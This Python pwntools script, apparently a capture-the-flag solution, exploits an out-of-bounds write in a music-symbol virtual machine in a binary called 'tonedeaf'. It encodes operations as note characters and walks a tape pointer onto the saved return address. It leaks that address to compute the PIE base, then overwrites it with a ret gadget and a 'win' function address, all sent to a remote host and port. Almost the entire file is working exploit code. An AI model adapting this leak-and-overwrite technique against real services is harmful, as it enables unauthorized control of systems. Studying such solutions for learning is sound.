#!/usr/bin/env python3

import sys
from pwn import *

local = False

BINARY = "./tonedeaf"
elf = context.binary = ELF(BINARY, checksec=False)

# vuln: OOB write, ptr can be moved outside tape w/o bounds check

# start of tape is at rbp-0x90
# saved rip at rbp+0x08
# pwndbg> p/d 0x08-(-0x90)
# $5 = 152
TAPE_TO_SAVED_RIP = 152

# next instruction in main after rehearse rets
#   0x00000000000015dd <+185>:   call   0x1233 <rehearse>
#   0x00000000000015e2 <+190>:   mov    eax,0x0
# offset only cuz PIE
SAVED_RIP_OFFSET = 0x15e2

# win
IT_IS_TIME_GO_OFFSET = 0x11c9

def emit_op(op, state):
    symbols = ["♬", "♫", "♪"]
    result = ""
    for bit, symbol in enumerate(symbols):
        wanted = (op >> bit) & 1
        if state[bit] != wanted:
            result += symbol
            state[bit] ^= 1
    return result + "♩"

def encode_ops(ops):
    state = [0, 0, 0]
    return "".join(emit_op(op, state) for op in ops)

def build_payload():
    # make vm ptr point to saved rip
    ops = [0] * TAPE_TO_SAVED_RIP

    # leak 8 bytes there
    for _ in range(8):
        ops.append(4)  # putchar(*ptr)
        ops.append(0)  # ptr++

    # go back 8 bytes
    ops.extend([1] * 8)

    # overwrite 16 bytes
    for _ in range(16):
        ops.append(5)  # *ptr = getchar()
        ops.append(0)  # ptr++

    return encode_ops(ops).encode()

def exploit(p):
    payload = build_payload()

    print((p.recvuntil(b"Time go fishing, question? ")).decode(errors="ignore"), end="", flush=True)
    p.sendline(payload)
    
    print((p.recvuntil(b"You say " + payload + b"\n")).decode(errors="ignore"), end="", flush=True)

    leak = p.recvn(8)
    saved_rip = u64(leak)
    pie_base = saved_rip - SAVED_RIP_OFFSET
    it_is_time_go = pie_base + IT_IS_TIME_GO_OFFSET
    ret = pie_base + 0x101a

    log.info(f"saved RIP     : {saved_rip:#x}")
    log.info(f"PIE base      : {pie_base:#x}")
    log.info(f"it_is_time_go : {it_is_time_go:#x}")

    p.sendline(p64(ret) + p64(it_is_time_go))

    p.interactive()

if __name__ == "__main__":
    if local:
        p = process(BINARY)
    else:
        if len(sys.argv) < 3:
            print(f"Usage: {sys.argv[0]} <host> <port>")
            sys.exit(1)
        host = sys.argv[1]
        port = int(sys.argv[2])
        p = remote(host, port)

    exploit(p)
